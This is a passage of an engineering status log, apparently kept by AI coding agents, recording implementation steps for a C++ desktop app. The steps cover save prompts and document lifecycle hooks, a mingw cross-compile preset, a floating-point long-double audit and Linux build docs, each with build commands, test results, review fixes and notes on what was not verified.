Mutation families in test 2 (each from a saved baseline, equality checked in both directions and the byte change asserted so no row is vacuous): addPart, moveNode, deleteNode, updateNodeData, deleteEdge, clearGraph, workshop route write, setAmbient, setEdgeLine, workshop transform write (existing and new node), load-rect edit, component rename, importPlateMesh (empty plate and replacing a mesh), transient profile edit on a labelled source, plate.loop edit, voxelSize, solveFor toggle, view and selection, a published plate result, and an input-revision bump. The last four change no saved byte and leave the design clean. Every family held; none needed a special case.

Environment note, not a code defect: the first gate run reported `cryostudio::region_editor_model` failing ("the scan found the header's constants"). That test opens a header through `__FILE__`, and `gates.sh` sets `CCACHE_BASEDIR`, which makes ccache turn `__FILE__` into a path relative to the build directory, so the test could not find the header from ctest's working directory. The object had been rebuilt because `app_state.hpp` changed. Recompiling that one object with `CCACHE_DISABLE=1` made the test pass, and the gate was re-run clean. Any step that changes a header included by `region_editor_model_test` and builds through `gates.sh` on a cold cache can hit the same thing.

Not executed here: nothing in this step is Windows-only; the new code has no `_WIN32` branch, and the cross build compiles it.

### 1A.2 — Prompt, title, New, Save As, Exit, demo, lifecycle hooks (2026-11-17, branch `agent/e17/1a.2-save-prompt`, pull request opened by the orchestrator)

Built on `agent/e17-e18-integration` at `c2294ce` in worktree `/home/jiachengliu/cryo-wt/lane1`, preset `dev-linux-gcc`.

Change-table rows this step builds, worked out from the step text, the kickoff line and the spec's "Shell control flow", "Document lifecycle hooks" and "User interface" sections before any edit:

| File | Part built in 1A.2 | Left for a later step |
| --- | --- | --- |
| `native/apps/cryostudio/document_session.hpp`, `.cpp` (add) | `PendingAction`, `DocumentEvent`, the three lifecycle hook lists, the prompt policy (deferred request, clean runs, modified prompts, Save / Don't Save / Cancel), the Save and Save As path with `afterDocumentSaved`, the title formatter | recent list (1A.3); autosave scheduler and writer, its writer-delay test hook, recovery scan and lock (1A.4) |
| `native/apps/cryostudio/tests/document_session_test.cpp` (add) | policy, title and lifecycle hook cases (tests 6 and 7) | recent-list part of test 6 (1A.3); the autosave case of test 7 and test 8 (1A.4) |
| `native/apps/cryostudio/window_startup.hpp`, `.cpp` | `saveWindowDesign` takes `AppState&` and calls `markDocumentSaved`; `openWindowDemo` | — |
| `native/apps/cryostudio/window_staging.cpp` | `stageDemo` uses `openWindowDemo`; no rebase after the mesh import | — |
| `native/apps/cryostudio/window_app.cpp` | File menu in the agreed order with the Open Recent and Export slots, shortcuts, deferred `PendingAction`, the prompt modal, title refresh, draft-pending check, hook registration (`flushWorkshopWrites` before; transient, viewport and view reset after), close interception, `--simulate-close-at` | Open Recent entries (1A.3); recovery modal, autosave tick and shutdown cleanup (1A.4); Export submenu contents (1C.5) |
| `native/apps/cryostudio/gpu_window.hpp`, `.cpp` | `setTitle`, `cancelClose`, `requestClose` | — |
| `native/apps/cryostudio/ui/chrome_state.hpp` | `onNewDesign`, `onSaveDesignAs`, `onOpenRecent`, `modified` | — |
| `native/apps/cryostudio/ui/top_bar.cpp` | `Save*###save` label and width | — |
| `native/apps/cryostudio/cli_options.hpp`, `.cpp`, `tests/cli_options_test.cpp` | `simulateCloseAt`, hidden `--simulate-close-at N` (requires `--frames`), its parse and rejection cases | `stateDir` and `--state-dir` (1A.3) |
| `native/apps/cryostudio/tests/window_startup_test.cpp` | Save As, failed save and demo cases (test 4) | — |
| `native/apps/cryostudio/tests/window_staging_test.cpp` | modified-at-start cases per startup source (test 5) | — |
| `native/apps/cryostudio/window_lifecycle_e2e.cmake` | the simulated-close cases of test 9 | the recovery-scan case (1A.4) |
| `native/apps/cryostudio/CMakeLists.txt` | `document_session.cpp` in `cryostudio`; `cryostudio_document_session_test` (labels `cpu;app`) | — |

Not this step: the `native/libs/app` rows (1A.1, merged), `native/apps/cryostudio/README.md`, `CLAUDE.md`, `AGENTS.md`, `docs/PLAN-v2.md` and `docs/RELEASE-NOTES.md` (1A.6), and the four web rows (1A.5).

Design as built (names other steps call):

- `document_session.hpp`: `enum class PendingAction {Close, Open, OpenRecent, New, LoadDemo, Recover}`; `struct DocumentEvent {DocumentEventKind kind; std::optional<std::string> previousPath, newPath;}` with `enum class DocumentEventKind {Open, OpenRecent, New, LoadDemo, Recover, Save, SaveAs}`; `class DocumentSession` with the public hook lists `std::vector<DocumentHook> beforeDocumentReplace, afterDocumentReplaced, afterDocumentSaved` (`DocumentHook = std::function<void(const DocumentEvent&)>`, run in registration order), `request(PendingAction, std::string argument)`, `resolve(const DocumentPorts&)`, `answer(PromptChoice, const DocumentPorts&)` and `save(SaveMode, const DocumentPorts&)`; `formatWindowTitle(path, modified, recoveredFrom)` and `documentDisplayName(path)`. `DocumentPorts` carries the shell's effects as `std::function`s, so the policy has no ImGui, Vulkan or AppState dependency.
- Order of a replace: prompt (when modified), then Open's file dialog, then `beforeDocumentReplace`, then `DocumentPorts::replaceDocument`, then `afterDocumentReplaced`. A prompt Save fires `afterDocumentSaved` before the replace hooks. A cancelled prompt or dialog fires nothing, a failed replace fires the before hooks only, a failed save fires nothing, and Close fires no hook. Save, Save As, Ctrl+S, the menu and the top bar all go through `DocumentSession::save`.
- Shell (`window_app.cpp`): `registerShellDocumentHooks` registers, first in each list, `flushWorkshopWrites` (before) and the transient reset, Plate Lab viewport reset, banner clear and `setView(Builder)` (after); 1B, 2E and 2F append theirs. `makeDocumentPorts` is the only replace path (Open, Open Recent, New via `newDesign(NativeQualifiedDefaults)`, demo via `openWindowDemo`; Recover returns an error until 1A.4). A window close request is withdrawn with `GpuWindow::cancelClose` and queued as `PendingAction::Close`; the loop ends only after Close runs. The modified marker is `documentDirty()` or a pending transient draft; the title and the `Save*###save` button use a copy refreshed at most every 250 ms and at once after a replace, save or prompt answer. Save commits a pending draft through the same `commitTransientDraft` that Run now calls.
- `openWindowDemo(AppState&, WindowDocumentSession&, demoId, error)` uses `PlateCreationPolicy::NativeQualifiedDefaults`, the policy of the shell's `AppState`; the spec does not name a policy parameter.
- `Options::simulateCloseAt` is `std::optional<int>`; `--simulate-close-at N` needs an integer `N \geq 0` and `--frames` (either order), and fails parsing otherwise (exit 2 through `main`). It is not in the README (hidden, as the spec says).

Commands and the lines relied on:

- `cd native && cmake --preset dev-linux-gcc -DCMAKE_C_COMPILER_LAUNCHER=ccache -DCMAKE_CXX_COMPILER_LAUNCHER=ccache`, then `ninja -C native/build/dev-linux-gcc -j 8`: builds with `-Wall -Wextra -Werror`.
- `ctest --test-dir native/build/dev-linux-gcc -R 'cryostudio::(document_session|window_startup|window_staging|cli_options)|gpu::window_lifecycle' --output-on-failure`: `100% tests passed, 0 tests failed out of 5`.
- Direct runs of the built app (`--open validation/designs/cpu-evap-import.design.json`, mesh `validation/meshes/cpu-evap.stl`): with `--mesh ... --frames 8 --simulate-close-at 2` it printed `close: unsaved prompt`, `rendered 8 frames`, `shutdown clean`, exit 0; without `--mesh` it printed `close: clean exit`, `rendered 4 frames`, `shutdown clean`. Plain `--frames 6 --simulate-close-at 1` and `--load-demo r290-chiller-1kw` printed `close: clean exit` (plain launch and a demo are clean). `--load-demo ... --ws-demo` printed `close: unsaved prompt`: Workshop seeding on mount counts as an edit, as the spec says. `--simulate-close-at 2` alone printed `--simulate-close-at requires --frames`, exit 2.
- Sensitivity, scratch edits each reverted before the commit: without `markDocumentSaved` in `saveWindowDesign`, test 4 failed (`a successful save marks the document saved`); without `newDesign` in `openWindowDemo`, test 4 failed on ambient, mesh and carry-over and test 5 failed (`--load-demo is a new design plus the demo graph`); with the prompt's Save ignoring a failed or cancelled save, test 6 failed for every action; with the after hooks fired on a failed replace, test 7 failed (`a failed Open logs before only`); with the main loop breaking on `shouldClose()` instead of intercepting it, `gpu::window_lifecycle` failed with `close_unsaved: stdout marker 'close: unsaved prompt' missing`.
- First `wincross.sh` run on `7c82fb0` failed: `window_app.cpp: error: 'DocumentEventA' in namespace 'cryostudio' does not name a type`. winspool.h (through `glfw3native.h`) defines `DocumentEvent` as a macro. Fixed in `d0acfae` by `#undef DocumentEvent` after that include and a guard in `document_session.hpp`; the spec's name is kept.
- Gates on the committed tree (`d0acfae`): `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane1 native`: `native build OK`, `100% tests passed, 0 tests failed out of 247`, `native ctest gate PASSED` (log `.gate-logs/native-ctest-20261117-072220.log`, with `cryostudio::document_session`, `cryostudio::window_startup`, `cryostudio::window_staging`, `cryostudio::cli_options`, `app::document_revision` and `gpu::window_lifecycle` passed). `/home/jiachengliu/cryo-baseline/wincross.sh /home/jiachengliu/cryo-wt/lane1`: `wincross compile check PASSED`.
- `npm run gates:web`: not run; no file under `src/`, `validation/`, `scripts/` or the package files changed.

Recorded, accepted (differences from the spec text, none changing the design):

- The spec names `DocumentEvent {kind, previousPath, newPath}` without the type of `kind`. It is `DocumentEventKind`, the five replace kinds plus `Save` and `SaveAs`, because a save is not a `PendingAction`. Save on an Untitled design that asks for a path reports `Save` with both paths.
- The open file dialog runs after the prompt (Save, then choose the file), so a cancelled dialog after Save keeps the saved design and runs no hook.
- `ChromeActions::onOpenRecent` is declared and wired to `PendingAction::OpenRecent` now (the chrome_state row is one row); the Open Recent submenu that calls it, and the Export submenu, are disabled slots until 1A.3 and 1C.5.
- `--simulate-close-at` makes the frame-limited loop honour a close request too; before, `--frames` ignored `shouldClose()`.

Not executed here:

- The recent-list part of test 6, the autosave part of test 7, test 8 and the recovery case of test 9 belong to 1A.3 and 1A.4 and do not exist yet.
- The `_WIN32` side (the `#undef DocumentEvent`, `glfwSetWindowTitle` and `glfwSetWindowShouldClose` on Win32, the IFileDialog Save As) is compile-checked only. Whether `glfwSetWindowShouldClose(false)` cancels Alt+F4 and the taskbar close on Windows stays on the spec's Not verified list.
- The prompt modal was exercised only headless under `--frames` (opened, not answered); the manual walk-through (test 11) is for the owner's Windows machine. The minimised-close fix (review fixes below) was exercised on X11 with the framebuffer forced to 0x0 under gdb; a real Windows minimise, taskbar close and logoff were not.

Review fixes (2026-11-17, commit `4b1912c`, after review verdict "changes requested"):

- Blocking, closing a minimised window. With the framebuffer at 0x0 the loop skipped every frame, so a withdrawn close request never reached `buildUi` and never resolved: a clean, minimised app closed from the taskbar or by a Windows logoff stayed open until restored. The zero-extent branch now calls `resolveCloseWhileMinimized`: it queues `PendingAction::Close` and resolves it at once through the same `resolveDocumentRequest`; a clean design exits (`close: clean exit`), and a modified design, or a request already pending, calls `glfwRestoreWindow` so the frames that show the prompt can run.
- Should fix, Workshop writes. `DocumentPorts::modified` now calls `flushWorkshopWrites` before `documentModified`, so a route edit inside the 300 ms debounce window counts for the prompt of every action, Close included. The throttled title marker does not flush, so the debounce is otherwise unchanged.
- Notes taken: Plate Lab Ctrl+Z, Ctrl+Shift+Z and Ctrl+Y are now gated on `!session.busy()`, like Ctrl+N, Ctrl+O and Ctrl+S. `DocumentSession::fire` iterates a copy of the hook list, so a hook may register hooks while it runs (they take effect from the next event); new `document_session` case that registers eight hooks from inside a hook (forcing a reallocation) and checks the order. The `chrome_state.hpp` E17-F1 question is left to the orchestrator or [F].
- Minimised-close check (scratch scripts, not committed): the built app ran under gdb with a Python breakpoint that makes `glfwGetFramebufferSize` report 0x0 once a flag file exists (X11 keeps a non-zero framebuffer when iconified, so iconifying alone does not reach this branch), and an Xlib `WM_DELETE_WINDOW` client message stood in for the taskbar close. Plain launch: `close: clean exit`, `shutdown clean`, exit 0, with no `glfwRestoreWindow` call. Modified launch (`--plate-demo native/tests/fixtures/plate-e13-two-dies.design.json --import-stl native/tests/fixtures/modules/legacy_cli/box-plate.stl`): still running after the close, one `glfwRestoreWindow` call, and running with the prompt once the framebuffer came back. Sensitivity: with the new call disabled in a scratch build (reverted before the commit), the plain launch was still running 4 s after the close and exited only when the framebuffer returned.
- Gates on the committed tree (`4b1912c`): `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane1 native`: `native build OK`, `100% tests passed, 0 tests failed out of 247`, `native ctest gate PASSED` (log `.gate-logs/native-ctest-20261117-073545.log`). `/home/jiachengliu/cryo-baseline/wincross.sh /home/jiachengliu/cryo-wt/lane1`: `wincross compile check PASSED` (log `.gate-logs/wincross-20261117-073652.log`). The commit after it changes only this document.
- Not executed here: the Workshop flush has no automated test (no headless path drives a route edit inside the debounce window and then a close); it was checked by reading and by the passing `gpu::window_lifecycle` close cases.

### P4 — mingw-w64 cross-compile check in the repo (2026-11-17, branch `agent/e17/p4-mingw-cross-check`, pull request opened by the orchestrator)

Built on `agent/e17-e18-integration`. Changed files: `native/cmake/toolchain-mingw-cross.cmake` (new, adapted from the out-of-repo `/home/jiachengliu/cryo-baseline/toolchain-mingw-cross.cmake`; no path outside the repo; header comment gives the purpose, the Ubuntu package `g++-mingw-w64-x86-64-posix` and the reason for each of the three allowances), `native/CMakePresets.json` (configure and build preset `check-mingw-cross`, no test preset, no existing preset touched), `native/README.md` (new section "Checking the Windows build from Linux"), and this file. No source file, `toolchain-w64devkit.cmake`, `CLAUDE.md` or `AGENTS.md` was edited. `git check-ignore -v native/build/check-mingw-cross` reports `native/.gitignore:2:/build/`, so the new build directory is untracked.

Commands and the lines relied on:

- `cd native && cmake --preset check-mingw-cross -DCMAKE_C_COMPILER_LAUNCHER=ccache -DCMAKE_CXX_COMPILER_LAUNCHER=ccache`: `-- Configuring done (1.6s)`, `-- Build files have been written to: /home/jiachengliu/cryo-wt/lane6/native/build/check-mingw-cross`.
- `cmake --build --preset check-mingw-cross -j 8` (ccache dir `/home/jiachengliu/.cache/ccache-cryo`), real 2m14s, exit status 0. Last lines: `[777/779] Building CXX object apps/cryostudio/CMakeFiles/cryostudio_design_lower_jet_test.dir/tests/design_lower_jet_test.cpp.obj`, `[778/779] Linking CXX executable apps/cryoparity/cryoparity.exe`, `[779/779] Linking CXX executable apps/cryostudio/cryostudio_design_lower_jet_test.exe`. The step count is 779 here and 763 in the earlier out-of-repo run because the tree has grown since.
- `cmake --preset dev-linux-gcc ...`: `-- Build files have been written to: .../native/build/dev-linux-gcc` (the existing Linux preset still configures).
- `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane6 native`, on the committed code (`f8cd3a0`): `native build OK`, `100% tests passed, 0 tests failed out of 246`, `native ctest gate PASSED`.
- `/home/jiachengliu/cryo-baseline/wincross.sh /home/jiachengliu/cryo-wt/lane6`: `wincross compile check PASSED` (this wrapper still uses the out-of-repo toolchain file; the in-repo file is exercised by the preset build above).
- `npm run gates:web`: not run, no file under `src/`, `validation/`, `scripts/` or the package files changed.

Review fixes (commit `a94542e`, after review of `f8cd3a0` and `b1c5724`): the toolchain comment no longer claims the posix-thread variant is needed for `std::thread` (the file names the -posix compilers; the win32 variant compiles such code too but was not tried on the whole tree); the shim headers are written with `file(CONFIGURE)` so a no-op reconfigure leaves them untouched (measured: `cmake --preset check-mingw-cross` again, then `ninja -n` prints `ninja: no work to do.`, where before it had 164 steps); the -O3 comment is re-wrapped to 100 columns; the README Layout block lists `toolchain-mingw-cross.cmake`. Re-run from a clean build directory: `[779/779] Linking CXX executable apps/cryostudio/cryostudio_solver_thread_test.exe`, rc 0. Gates on the committed code: native `100% tests passed, 0 tests failed out of 246`, `native ctest gate PASSED`; wincross `wincross compile check PASSED`. The last commit is docs-only.

Not executed here: the cross-built `.exe` files (cannot run on this host), anything under GCC 16.1 or MSVC. The in-repo preset was run only on Linux aarch64 with Ubuntu's GCC 13.3 mingw-w64; the owner's Windows machine does not need it. `gates.sh` and `wincross.sh` still live outside the repo and are not changed by this step.

### P2 — `long double` and epsilon audit (2026-11-17, branch `agent/e17/p2-long-double-audit`, pull request opened by the orchestrator)

Built on `agent/e17-e18-integration` at `32c63f8` in worktree `/home/jiachengliu/cryo-wt/lane5`, preset `dev-linux-gcc`. The audit, with one row per site, the fixes and the residual risks, is [e17-long-double-audit.md](e17-long-double-audit.md). Code commit `be1aff3`; this entry is the docs-only evidence commit after it.

Inventory: `long double` was used only in `libs/plate/src/adaptive_geometry.cpp`, `libs/plate/src/adaptive_channels.cpp` and `libs/conduction/src/adaptive_mesh.cpp` (plus two comments in `thin_features`). Every arithmetic site was classified width-dependent. No `L`-suffixed literal, `numeric_limits<long double>` or `long double` libm call exists elsewhere under `native/libs` or `native/apps`.

Measurement (scratch harness outside the repo, `/tmp/claude-1000/-home-jiachengliu/e9e91850-8b21-486d-ad81-fdb6115caf12/scratchpad/p2-audit/`). The three files were compiled with `long double` aliased to binary128, to emulated x87 (Boost `cpp_bin_float<64>` with x87's exponent range), to `double` and to the new double-double, and linked ahead of the worktree libraries into the 69 test executables that contain them. That gives 112 ctests, each logging hashes of every geometry, channel and mesh result, plus an 80-case probe of rotated and translated procedural meshes.

- Original code, corpus: all 112 pass in every format. Against binary128, x87 changes 7 of 14 channel records (centreline only). `double` changes 15 geometry records (normals) and 11 channel records (centreline, axial edges, bin and exchange areas; `L` by up to 22 ulps, `cadVolume` by up to 5).
- Original code, probe: x87 changes 4 of 80 outcomes and `double` changes 9. A Waterblock rotated by `(10^{-3}, 2\times10^{-3}, 3\times10^{-3})` rad prepares on binary128 and is refused with "Surface triangles intersect beyond their permitted shared edge/vertex." on x87 and `double`. The cause is line 117's shared-vertex excuse: `|1-t|` came out at 906 to `1.1\times10^{5}\,eps` in `double` and `6.3\times10^{4}` to `2.3\times10^{5}\,eps` in x87, where the exact value is 0.
- Domain anchoring search: of 4 million near-lattice CAD minima, the published `domain.min` differs from binary128 by one ulp in 133 cases on x87 and 452,324 on `double`. Double-double differs in none.
- Refinement threshold search (`exceedsTarget`): x87 and `double` disagree with binary128 at constructed near-threshold targets. The new exact rule equals binary128 on all 74,231 targets searched.
- Double-double accuracy against a 400-bit reference, 2,000,000 operand pairs: at most `1.30u^2` (+), `1.32u^2` (−), `1.83u^2` (×), `1.58u^2` (÷), `2.37u^2` (√), with `u=2^{-53}`. The bound used is `16u^2=2^{-102}`.
- First pass (before review): the production sources, run through the same logging, were identical to the original binary128 build on all 387 corpus records then present and on all 135 probe records. The review showed that this agreement did not extend to small rotations; see the review fixes below.

Mutation runs: the original source in each format, linked with the new tests.

| Test | binary128 | x87 | `double` | this change |
| --- | --- | --- | --- | --- |
| `plate::adaptive_geometry` (rotated Waterblock prepares; rotated cylinder never `SelfIntersection`; `DoubleDouble` checks) | pass | FAIL (Waterblock, cylinder) | FAIL (Waterblock, cylinder) | pass |
| `plate::adaptive_channels` (curved centreline points are the correctly rounded section centroids) | pass | FAIL (3 points) | FAIL (250 points) | pass |
| `cpu::adaptive_mesh` (two near-threshold 4 mm cubes refine to 512 cells) | pass | FAIL (second cube) | FAIL (both) | pass |

Version: `AdaptivePlateField::algorithmVersion` moves to `adaptive-hmm-0.1.1`, the single bump for P1 and P2. `git grep` finds no test, fixture or golden pinning `adaptive-hmm-0.1.0`. `export_stamp`, `plate_cli_json`, the results panel and the plate provenance read the field. The P1 entry above, spec 2D and the E16 evidence files keep `0.1.0` as records.

Gate commands and results (on the committed code, `be1aff3`):

- `ctest --test-dir native/build/dev-linux-gcc -R 'adaptive|e16|geometry' -j 6` before the commit: `100% tests passed, 0 tests failed out of 17`.
- `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane5 native`: `native build OK`, `100% tests passed, 0 tests failed out of 245`, `native ctest gate PASSED (log: /home/jiachengliu/cryo-wt/lane5/.gate-logs/native-ctest-20261117-073718.log)`. In that run `plate::adaptive_channels` passed in 1.28 s, `plate::adaptive_geometry` in 0.64 s, `cpu::adaptive_mesh` in 0.01 s and `cryostudio::e16_defaults` in 59.67 s.
- `/home/jiachengliu/cryo-baseline/wincross.sh /home/jiachengliu/cryo-wt/lane5`: `[583/583] Linking CXX executable apps/cryostudio/cryostudio_design_lower_jet_test.exe`, `wincross compile check PASSED`. The log shows `adaptive_mesh.cpp`, `adaptive_geometry.cpp`, `adaptive_channels.cpp` and their tests compiled with mingw-w64. Compile and link only; nothing executed.
- `gates:web`: not run. No file under `src/`, `validation/`, `scripts/` or the package files changed.

Not executed here: the battery on the Windows machine, and the `native-msvc` check. x87 and `double` were emulated, not run. The cost against hardware x87 on Windows is bounded by the plain-`double` measurement below, not measured. To re-record on Windows after P1 and P2 merge: run the native battery, and treat any locally kept Adaptive output (exports, Adaptive `--dump-plate-json`, an E16 `qualify-e16.ps1` summary) as superseded by `adaptive-hmm-0.1.1`. Curved-channel centrelines there can move by one `double` ulp, and rotated CAD that x87 refused can now prepare. Nothing in the repo is byte-pinned to these values.

#### P2 review fixes (2026-11-17, [F] ruling 21)

The review found that the shared-vertex excuse `|t| \le 4\,eps` or `|t-1| \le 4\,eps` assumed double-double computes the crossing parameter `t` exactly; it does not, and neither did binary128 (17 of 180 rotated Waterblocks falsely refused in binary128, 23 in double-double). [F] ruling 21 accepted double-double and set two conditions: an exact sign for the excuse, and a measured cost. Code commit `c8d3a30`; this entry is the docs-only evidence commit after it.

- Fix: `incidentOverlap` decides an edge incident to the shared vertex by an exact orientation sign (off the target's plane it touches only at the shared vertex; in the plane it overlaps iff it lies in the target's closed corner), and two triangles sharing an edge by exact coplanarity and an exact fold sign. The T-junction collinearity test falls back to the exact signs when a coordinate difference is not one double. The signs come from `detail::Expansion` (Shewchuk's nonoverlapping expansions) in `double_double.hpp`. Derivation in the code comments and the audit.
- Wide probe (`/tmp/claude-1000/-home-jiachengliu/e9e91850-8b21-486d-ad81-fdb6115caf12/scratchpad/p2-audit/fix/`): nine fixtures, rotations of `10^{-8}` to `10^{-2}` rad about x, y, z and random axes, offsets up to 100 m, 2,394 preparations per build. Valid solids refused as self-intersecting: old binary128 26, emulated x87 101, `double` 162, first pass 32, this change 0. The reviewer's 180-case probe: 0 (was 17, 23 and 74). Against binary128 the only outcome changes are those refusals (12 now prepare, 14 rotated cylinders are refused as unresolved at the requested resolution); every other preparation is bit-identical.
- Remaining refusals on the probe, identical in every build: 989 open-edge refusals on the five T-junction fixtures, where rotation and float rounding move the T-junction vertex up to `1.9\times10^{-9}` m off its edge (a real crack, never healed), and 165 unresolved-at-resolution refusals (28 prepare at half the minimum cell). Recorded in the audit with examples.
- Corpus rerun (112 ctests, instrumented): 417 records, 409 bit-identical to the binary128 build; the 8 that differ are the four new small-rotation test cases, which binary128 refused.
- Tests added: the Waterblock rotated by `10^{-8}` to `3\times10^{-5}` rad about two generic axes prepares with the axis-aligned topology (fails on binary128 4 of 12, x87 11, `double` 12, first pass 5); four bipyramids crossing beyond a shared vertex or folded over a shared edge are refused with the expected triangle pair (fail when the shared-vertex or shared-edge test is mutated away). The curved-centreline reference in `plate::adaptive_channels` is now an exact expansion bracket, not a double-double evaluation; it still fails on x87 (3 points) and `double` (250).
- Cost (min of three interleaved runs; other worktrees loaded the machine): Adaptive geometry preparation on the E16 benchmark workloads is 211.0 ms against 29.1 ms for the old code in hardware `double` (`sample-e0`, 7.24 times), 9.2 against 2.3 ms (`contact-assembly`) and 24.5 against 7.7 ms (`curved-cavity`); automatic runs are 4.67 against 3.18 s (`sample-e0`, 1.47) and 0.283 against 0.134 s (`curved-cavity`); `cryostudio::e16_defaults` is 57.3 against 54.2 s (Waterblock 27.4 against 27.5 s, pots up to 1.57 times). The predicates take 43%, 30% and 4% of those runs' samples; ray casting, the nearest-normal search and the triangle–box test dominate, the exact excuses take 0.05%. E16 budgets (60 s pots, 45 s Waterblock, recorded 41.1 s on Windows) keep their margin. A filtered predicate in `Geometry::ray`, `nearest`/`triangleDistance` and `triangleBox` would recover the preparation cost; reported in the audit, not built.

Gate commands and results (on the committed code, `c8d3a30`):

- `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane5 native`: `native build OK`, `100% tests passed, 0 tests failed out of 245`, `native ctest gate PASSED (log: /home/jiachengliu/cryo-wt/lane5/.gate-logs/native-ctest-20261117-103137.log)`. `plate::adaptive_geometry` passed in 1.19 s, `plate::adaptive_channels` in 1.27 s, `cpu::adaptive_mesh` in 0.01 s, `cryostudio::e16_defaults` in 58.06 s.
- `/home/jiachengliu/cryo-baseline/wincross.sh /home/jiachengliu/cryo-wt/lane5`: `[150/150] Linking CXX executable apps/cryostudio/cryostudio_e16_defaults_test.exe`, `wincross compile check PASSED` (log `.gate-logs/wincross-20261117-103240.log`, which shows `adaptive_geometry.cpp`, `adaptive_channels.cpp` and both tests compiled with mingw-w64). Compile and link only.
- `gates:web`: not run. No file under `src/`, `validation/`, `scripts/` or the package files changed.

### P3 — Linux build and gate documentation (2026-11-17, branch `agent/e17/p3-linux-build-docs`, pull request opened by the orchestrator)

Built on `agent/e17-e18-integration` at `3aa23d3`, worktree `/home/jiachengliu/cryo-wt/lane6`. Documentation, one CMake comment and two preset description strings only: no source, no build flag, no preset setting changed. Code commit `1ca4993`; this status entry is a docs-only commit after it, so the gate logs are newer than the files they prove.

What changed:

- `native/README.md`: new "Build on Linux" section after the Windows one (the Windows heading no longer says "the only compiler here"): prerequisites, commands (submodule, configure, ninja, ctest, one test, by label, `-N`), and what differs from Windows (goldens, `gpu` tests and `shaderFloat64`, `long double`, `_WIN32` code, release lane). P4's cross-check section: the 102-character line is rewrapped, and the "proves" sentence names the `stringop-overflow` exception to `-Wall -Wextra -Werror`. The FP policy bullet drops `-O2` for GCC. `docs/design/e17-long-double-audit.md` does not exist on this branch, so the `long double` note points to D-E17-12.
- `CLAUDE.md` and `AGENTS.md`, Commands section: a "Native on Linux" block next to the PowerShell one, the "only local compiler is w64devkit" sentence made true for both platforms, one `npm ci` note for a fresh clone (the lockfile install this machine used; `npm install` stays forbidden), the Linux tolerance-gate note, and "(no `.exe` on Linux)". Nothing in the determinism rules, validation section or process conventions was touched.
- `native/cmake/Warnings.cmake` comment and the `dev-w64devkit` and `dev-linux-gcc` description strings in `native/CMakePresets.json`: `-O2` replaced by CMake's default Release flags `-O3 -DNDEBUG` plus `-std=c++20 -ffp-contract=off`. The MSVC line keeps `/O2` (MSVC is not what the paragraph is about).

Commands and the lines relied on:

- Real flags, from the generated build files: `grep -h "FLAGS = " native/build/dev-linux-gcc/build.ninja | sort | uniq -c | sort -rn` gives `491   FLAGS = -O3 -DNDEBUG -std=c++20 -Wall -Wextra -Werror -ffp-contract=off`, `200   FLAGS = -O3 -DNDEBUG` and `44   FLAGS = -O3 -DNDEBUG -std=c++20 -w -ffp-contract=off`. `grep -n "CMAKE_CXX_FLAGS_RELEASE" CMakeCache.txt` gives `-O3 -DNDEBUG`. No `-O2` appears in `build.ninja`, `native/CMakeLists.txt` or `native/cmake/`. Not checked: the same flags on w64devkit (CMake's GNU default is the same; that machine is the owner's).
- Prerequisites, each checked here: `g++ --version` (13.3.0), `cmake --version` (3.28.3), `ninja --version` (1.11.1), `python3 --version` (3.12.3), `git --version` (2.43.0); `dpkg -S` of `X11/Xlib.h`, `X11/extensions/{Xrandr,Xinerama,XInput2,shape}.h`, `X11/Xcursor/Xcursor.h` and `X11/XKBlib.h` names `libx11-dev`, `libxrandr-dev`, `libxinerama-dev`, `libxi-dev`, `libxext-dev` and `libxcursor-dev`; `native/third_party/glfw/src/CMakeLists.txt` requires those headers when `GLFW_BUILD_X11=ON` and `native/CMakeLists.txt` sets `GLFW_BUILD_WAYLAND=OFF`; `vulkaninfo --summary` lists `NVIDIA GB10` and `llvmpipe` and `vulkaninfo | grep shaderFloat64` prints `shaderFloat64 = true` for both. `generate_headers.py` imports only the standard library. The `libxkbcommon-dev`, Wayland and `glslang-tools` packages are not needed by this preset.
- Clean-directory proof of the README section: `cd native && cmake --preset dev-linux-gcc -B build/p3-proof -DCMAKE_C_COMPILER_LAUNCHER=ccache -DCMAKE_CXX_COMPILER_LAUNCHER=ccache`: `-- Configuring done (1.2s)`, `-- Build files have been written to: /home/jiachengliu/cryo-wt/lane6/native/build/p3-proof`. `ninja -C build/p3-proof -j 8`: `[785/785] Linking CXX executable apps/cryostudio/cryostudio_design_lower_jet_test`, real 3m10s with a ccache of other worktrees. The new `build.ninja` carries the same three `FLAGS` lines. `ctest --test-dir build/p3-proof -R 'plate::system'`: `1/1 Test #96: plate::system ... Passed 14.00 sec`, `100% tests passed, 0 tests failed out of 1` (a `cpu;plate` test). `-R 'canary::fp_contract'`: `Passed`. `-L gpu`: `100% tests passed, 0 tests failed out of 19`. `-L cpu -N`: `Total Tests: 193`. The directory was deleted afterwards.
- `diff <(tail -n +2 CLAUDE.md) <(tail -n +2 AGENTS.md)`: no output, exit 0.
- `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane6 native`, on `1ca4993`: `native build OK`, `100% tests passed, 0 tests failed out of 247`, `native ctest gate PASSED`.
- `/home/jiachengliu/cryo-baseline/wincross.sh /home/jiachengliu/cryo-wt/lane6`: `[261/261] Linking CXX executable libs/app/app_app_state_test.exe`, `wincross compile check PASSED`.
- Review fixes, code commit `cb1e00b` (documentation only): the README "Goldens" bullet is split into web goldens (minted on win32/node24, `goldens:check` is a tolerance gate off that environment) and native goldens (native self-goldens from `cryostudio` on the Windows box; the floodedPool cases use the tolerance tier on every machine unless `-DCRYO_GOLDEN_BYTE_REFERENCE=ON`, per `apps/cryostudio/CMakeLists.txt`); the same correction in `CLAUDE.md` and `AGENTS.md` (diff of everything below line 1: identical); x86-64 marked unverified in the README, `CLAUDE.md` and `AGENTS.md`; the "same targets" sentence now says same cache settings except `CRYO_GLSLANG=OFF`; the "run cmake again for a new file" sentence replaced by "ninja re-runs CMake when a CMakeLists.txt changes"; the edited lines rewrapped to 100 columns. The `build.ninja` line counts above (491, 200, 44) came from an earlier tree state; the reviewer saw 494, 201, 44 with the same FLAGS strings. Gates re-run on `cb1e00b`: native `100% tests passed, 0 tests failed out of 247`, `native ctest gate PASSED`; wincross `wincross compile check PASSED`. This status edit is the docs-only commit after it.
